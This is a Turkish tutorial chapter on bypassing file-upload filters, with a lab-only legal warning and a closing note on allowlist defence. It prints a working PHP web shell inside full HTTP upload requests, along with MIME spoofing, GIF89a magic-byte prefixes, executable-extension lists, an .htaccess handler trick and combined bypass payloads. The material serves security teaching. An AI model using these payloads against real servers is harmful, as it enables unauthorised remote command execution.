---
title: "Bölüm 4 - Filtre Atlatma Teknikleri"
ana-not: "[[00_Unrestricted_File_Upload_İndeks]]"
tarih: 2026-12-26
aliases:
  - File Upload Filtre Atlatma
  - File Upload Bypass
  - Magic Header
  - Dosya İmzası
tags:
  - siber-guvenlik
  - web
  - file-upload
  - filtre-atlatma
---

# Bölüm 4 - Filtre Atlatma Teknikleri

> 📚 [İndeks](00_Unrestricted_File_Upload_%C4%B0ndeks.md) · ⬅️ [Bölüm 3](03_Zafiyeti_Tespit_Etmek.md)

> [!WARNING]
> **Yasal uyarı**
> Bu teknikleri yalnızca kendi lab ortamında veya izinli hedeflerde dene.

Dosya yükleme zafiyeti bulunan uygulamalarda her zaman direkt olarak zararlı dosyayı yüklemek mümkün olmamaktadır. Blacklist (kara liste) ile bazı dosya uzantıları ya da MIME türleri engellenir veya whitelist (beyaz liste) ile yalnızca belirli türlere izin verilir. Bu durumda bir şekilde filtreyi bypass etmek (atlatmak) gerekmektedir.

Bu bölümde bu teknikler anlatılacaktır:

## MIME Type Atlatma
MIME Type, dosyanın türünü belirten ve sunucuya dosyanın nasıl işleneceğini söyleyen bir internet standardı. Saldırganlar, yanlış MIME türleri belirterek güvenlik kontrollerini atlatabilirler. Örnek: `image/jpeg`, `image/png`, `text/html`, `application/json`

Bazı uygulamalar, yüklenen dosyaların MIME türlerini kontrol ederek belirli dosya türlerinin yüklenmesini engeller. Ancak, MIME türlerini değiştirerek veya manipüle ederek bu filtreleri atlatmak mümkündür.

Sadece resim dosyalarının yüklenmesine izin veren uygulamaya php uzantılı bir dosya yüklenmeye çalışıldığında izin verilmeyen dosya formatından dolayı hata alındığı görülmektedir.

Sunucuya giden HTTP POST isteği Burp Suite Web Proxy yazılımı ile incelenmiş olup gerekli manipülasyon işlemleri gerçekleştirilmiştir.

Aşağıda, saldırganın zararlı bir PHP dosyasını resim dosyası olarak yüklemeye çalıştığı bir HTTP isteği gösterilmektedir:

```http
POST / HTTP/1.1
Host: example.com
Content-Length: 354
Cache-Control: max-age=0
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary6CZGdFhAqm0hjeeA
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.6367.118 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Accept-Language: tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7
Connection: close

------WebKitFormBoundary6CZGdFhAqm0hjeeA
Content-Disposition: form-data; name="input_image"; filename="cmd.php"
Content-Type: text/php

<?php
    if (isset($_GET['cmd'])) {
        system($_GET['cmd']);
    }
?>
------WebKitFormBoundary6CZGdFhAqm0hjeeA
Content-Disposition: form-data; name="submit"


------WebKitFormBoundary6CZGdFhAqm0hjeeA--
```

Saldırgan zararlı bir PHP dosyasını yüklemeye çalışıyor. Ancak, MIME türü `text/php` olarak belirtilmiş ve bu nedenle sunucu bu dosyayı kabul etmiyor.

```http
Content-Type: text/php
```

MIME türünü `image/png` olarak değiştirerek dosyayı yüklemeye çalışılır:

```http
Content-Type: image/png
```

Bu değişiklik ile sunucu, dosyanın bir resim dosyası olduğunu düşünerek yüklemeye izin verebilir.

`Content-Type` değeri istemci tarafından gönderilir ve saldırgan tarafından istenildiği gibi değiştirilebilir. Sunucu yalnızca bu değere (PHP'de `$_FILES['input_image']['type']`) bakıyorsa kontrol bu şekilde atlatılır. `mime_content_type` gibi dosyanın içeriğine bakan kontroller ise başlık değiştirilerek atlatılamaz; bunlar bir sonraki bölümdeki dosya imzası yöntemiyle atlatılmaya çalışılır.

İsteğin gönderilmesinin ardından zararlı dosyanın başarılı bir şekilde yüklendiği görülmektedir.

## File Signature - Magic Header (Dosya İmzası - Sihirli Bayt) Atlatma
Dosya imzası (magic header), bir dosyanın içeriğini tanımlayan belirli bir bayt dizisidir. Uygulamalar genellikle dosyanın türünü belirlemek için bu imzaları kontrol eder. Dosya imzası manipüle edilerek bu kontroller atlatılabilir.

Aşağıda, saldırganın zararlı bir PHP dosyasını yüklemeye çalıştığı bir HTTP isteği gösterilmektedir:

```http
POST / HTTP/1.1
Host: example.com
Content-Length: 354
Cache-Control: max-age=0
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryiXbT96o7HsUdrZoy
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.6367.118 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Accept-Language: tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7
Connection: close

------WebKitFormBoundaryiXbT96o7HsUdrZoy
Content-Disposition: form-data; name="input_image"; filename="cmd.php"
Content-Type: text/php

<?php
    if (isset($_GET['cmd'])) {
        system($_GET['cmd']);
    }
?>
------WebKitFormBoundaryiXbT96o7HsUdrZoy
Content-Disposition: form-data; name="submit"


------WebKitFormBoundaryiXbT96o7HsUdrZoy--
```

Sunucu bu isteği reddeder. Filtreyi atlatmak için dosyanın başına `GIF89a` eklenmiştir, bu da dosyanın bir GIF dosyası gibi görünmesini sağlar. GIF dosyaları `GIF87a` ya da `GIF89a` ile başlar; örneklerdeki `;` imzanın parçası değildir. Sunucu bu imzayı kontrol ederse, dosyanın bir resim dosyası olduğunu düşünebilir ve yüklemeye izin verebilir. Bu, saldırganın zararlı PHP kodunu yüklemesini sağlar.

**`cmd.php`**

```php
GIF89a;
<?php
    if (isset($_GET['cmd'])) {
        system($_GET['cmd']);
    }
?>
```

Aşağıda, saldırganın dosya imzasını manipüle ederek aynı dosyayı yüklemeye çalıştığı bir HTTP isteği gösterilmektedir:

```http
POST / HTTP/1.1
Host: example.com
Content-Length: 354
Cache-Control: max-age=0
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryDZr5C5w7CxV3fYnf
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.6367.118 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Accept-Language: tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7
Connection: close

------WebKitFormBoundaryDZr5C5w7CxV3fYnf
Content-Disposition: form-data; name="input_image"; filename="cmd.php"
Content-Type: text/php

GIF89a;
<?php
    if (isset($_GET['cmd'])) {
        system($_GET['cmd']);
    }
?>
------WebKitFormBoundaryDZr5C5w7CxV3fYnf
Content-Disposition: form-data; name="submit"


------WebKitFormBoundaryDZr5C5w7CxV3fYnf--
```

İsteğin gönderilmesinin ardından zararlı dosyanın başarılı bir şekilde yüklendiği görülmektedir. Bu örnekte sunucu `Content-Type` başlığına değil yalnızca dosyanın ilk baytlarına baktığı için istek kabul edilmiştir. Sunucu MIME türünü de kontrol ediyorsa `Content-Type` değeri de resim türüne çevrilmelidir.

## File Extension (Dosya Uzantısı) Atlatma

### Farklı Çalışan Uzantıları Kullanma
Aşağıda, belirtilen dillerdeki dosyaların çalıştırılabileceği uzantılar verilmiştir. Engellenen uzantılar bu uzantılar ile değiştirilerek blacklist (kara liste) ile yapılan filtre atlatılmaya çalışılabilir.

* **PHP:** `.php`, `.php2`, `.php3`, `.php4`, `.php5`, `.php6`, `.php7`, `.pht`, `.phtm`, `.phtml`, `.phar`
* **ASP:** `.asp`, `.aspx`, `.config`, `.ashx`, `.asmx`, `.aspq`, `.axd`, `.cshtm`, `.cshtml`, `.rem`, `.soap`, `.vbhtm`, `.vbhtml`, `.asa`, `.cer`
* **JSP:** `.jsp`, `.jspx`, `.jsw`, `.jsv`, `.jspf`, `.wss`, `.do`, `.action`

### `.htaccess` ile Çalıştırılabilir Dosya Uzantısı Ekleme
`.htaccess` dosyası, web sunucularında dizin bazlı yapılandırma ve güvenlik ayarlarını belirlemek için kullanılan bir dosyadır.

Web sunucusunda `.htaccess` dosyası kullanarak özel dosya uzantıları tanımlamak ve bu uzantıların PHP olarak işlenmesini sağlamak atlatma yöntemlerinden biridir.

Birinci adım olarak istenilen herhangi bir uzantılı web shell dosyası oluşturulur ve yüklenir. Burada `.bypass` uzantılı bir dosya oluşturulmuştur:

**`cmd.bypass`**

```php
<?php
    if (isset($_GET['cmd'])) {
        system($_GET['cmd']);
    }
?>
```

İkinci adım olarak aşağıdaki satırı içeren bir `.htaccess` dosyası aynı yükleme formuyla aynı dizine yüklenir. Böylece `.bypass` uzantılı dosyalar PHP olarak işlenir. Bunun için sunucunun `.htaccess` dosyalarına izin vermesi (Apache `AllowOverride` ayarı) gerekir:

**`.htaccess`**

```apache
AddHandler application/x-httpd-php .bypass
```

### NULL Byte (`%00`) Karakterler Kullanma
Dosya adına null byte (`%00`) eklenerek uzantı kontrolü atlatılmaya çalışılır (örneğin, `cmd.php%00.jpg`). Kontrol dosya adını `.jpg` ile biten bir ad olarak görür, dosya ise null byte'tan sonrası kesilerek `cmd.php` olarak kaydedilir. Bu yöntem yalnızca eski sürümlerde (PHP 5.3.4 öncesi) çalışır; güncel sistemlerde etkili değildir.

### Dosya Adı ve Uzantısında Büyük/Küçük Harf Kullanımı
Filtre uzantıyı büyük/küçük harf duyarlı karşılaştırıyorsa uzantı `cmd.pHp` gibi yazılarak kontrol atlatılabilir. Ancak Linux üzerindeki Apache gibi sunucular da uzantıyı büyük/küçük harf duyarlı eşleştirdiği için dosya yüklense bile PHP olarak çalışmayabilir; bu yöntem daha çok Windows sunucularında sonuç verir.

## Teknikleri Birleştirmek
Uygulamalar çoğu zaman tek bir kontrolle yetinmez; uzantıyı, MIME türünü ve dosya imzasını birlikte kontrol edebilir. Böyle durumlarda yukarıdaki teknikler aynı istekte birlikte kullanılır. Hangi kontrolün olduğunu anlamak için Burp Suite'te isteği tekrar tekrar gönderip her seferinde yalnızca bir şeyi değiştirin: önce `Content-Type` değerini, sonra uzantıyı, en son dosyanın ilk baytlarını. Alan adı (`name`) ve isteğin geri kalanı aynı kalır; yalnızca `filename`, `Content-Type` ve dosya içeriği değiştirilir.

**Kontrol:** `.php` uzantısı engelli ve yalnızca resim MIME türlerine izin veriliyor.

**Bypass Yöntemi:** Çalışan başka bir uzantı ve resim MIME türü birlikte kullanılır:

```http
Content-Disposition: form-data; name="input_image"; filename="cmd.phtml"
Content-Type: image/jpeg
```

**Kontrol:** Uzantı ve MIME türünün yanında dosya imzası da kontrol ediliyor.

**Bypass Yöntemi:** Uzantı ve MIME türü değiştirilir, dosyanın başına resim imzası eklenir:

```http
Content-Disposition: form-data; name="input_image"; filename="cmd.pht"
Content-Type: image/gif

GIF89a;
<?php system($_GET['cmd']); ?>
```

**Kontrol:** `.php` ve `.phtml` uzantıları engelli, MIME türü kontrol ediliyor.

**Bypass Yöntemi:** Listedeki başka bir PHP uzantısı denenir, MIME türü resim yapılır:

```http
Content-Disposition: form-data; name="input_image"; filename="cmd.php3"
Content-Type: image/png
```

Dosya yüklendi diye çalışacağı kesin değildir: sunucu her uzantıyı PHP olarak işlemeyebilir. Yüklenen dosyayı tarayıcıda açıp komutun çalıştığını kontrol edin; çalışmıyorsa listedeki başka bir uzantıyı deneyin. Örneğin dosya `uploads/cmd.phtml` olarak yüklendiyse `http://example.com/uploads/cmd.phtml?cmd=id` adresi açılır; komutun çıktısı sayfada görülüyorsa dosya PHP olarak çalışmaktadır.

> [!TIP]
> **Ek not (kaynak metne ait değil)**
> - **Büyük/küçük harf:** Sonuç Apache'nin ayarına bağlıdır. PHP `AddHandler` veya `AddType` ile tanımlıysa Apache uzantıyı büyük/küçük harf duyarsız eşleştirir ve `cmd.pHp` Linux'ta da çalışabilir. `FilesMatch` ile tanımlıysa (Debian/Ubuntu varsayılanı) eşleşme duyarlıdır ve çalışmaz.
> - **`.htaccess` yöntemi:** Buradaki `AddHandler` satırı PHP'nin Apache modülü (mod_php) olarak çalıştığı sunucular içindir. PHP-FPM kullanan sunucularda bu satır işe yaramaz. Nginx ise `.htaccess` dosyalarını hiç okumaz.
> - **Savunma:** Bu tekniklerin çoğu kara listeyi veya yalnızca MIME/imza kontrolünü hedef alır. [Bölüm 3](03_Zafiyeti_Tespit_Etmek.md)'teki gibi yalnızca resim uzantılarına izin veren bir beyaz liste `.phtml`, `.pht` ve `.htaccess` yüklemelerini reddeder.
> - İstekleri değiştirip tekrar göndermek için: [Burp Suite - Repeater](../Burp_Suite/07_Repeater.md).

---
> 📚 [İndeks](00_Unrestricted_File_Upload_%C4%B0ndeks.md) · ⬅️ [Bölüm 3](03_Zafiyeti_Tespit_Etmek.md) · ➡️ [Bölüm 5](05_Web_Shell_Listesi.md)
